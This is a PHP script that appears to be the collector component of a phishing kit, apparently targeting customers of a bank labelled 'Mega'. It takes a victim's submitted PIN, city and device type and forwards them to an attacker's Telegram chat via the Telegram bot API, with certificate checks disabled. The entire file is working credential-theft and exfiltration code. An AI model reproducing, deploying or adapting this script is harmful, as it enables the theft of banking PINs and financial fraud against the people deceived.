<?php
header('Content-Type: text/html; charset=utf-8');
mb_internal_encoding('UTF-8');
mb_http_output('UTF-8');
// https://req100.wasmer.app/pin.php
include "./send.php";

$data = json_decode(file_get_contents('php://input'), true);

$pin = $data['pin'] ?? 'Tidak diketahui';
$kota = $data['current_city'] ?? 'Tidak diketahui'; 
$deviceType = $data['current_deviceType'] ?? 'Tidak diketahui';

$message = "Mega\n\n";

$message .= "𝐏𝐈𝐍: $pin\n\n";
$message .= "Kota: $kota\n";
$message .= "Device: $deviceType\n";

$url = "https://api.telegram.org/bot{$id_bot}/sendMessage";
$params = [
    'chat_id' => $telegram_id,
    'text' => $message,
    'parse_mode' => 'HTML'
];

$ch = curl_init();
curl_setopt($ch, CURLOPT_URL, $url);
curl_setopt($ch, CURLOPT_POST, true);
curl_setopt($ch, CURLOPT_POSTFIELDS, $params);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
curl_setopt($ch, CURLOPT_TIMEOUT, 10);

$result = curl_exec($ch);
curl_close($ch);

echo 'ok';
?>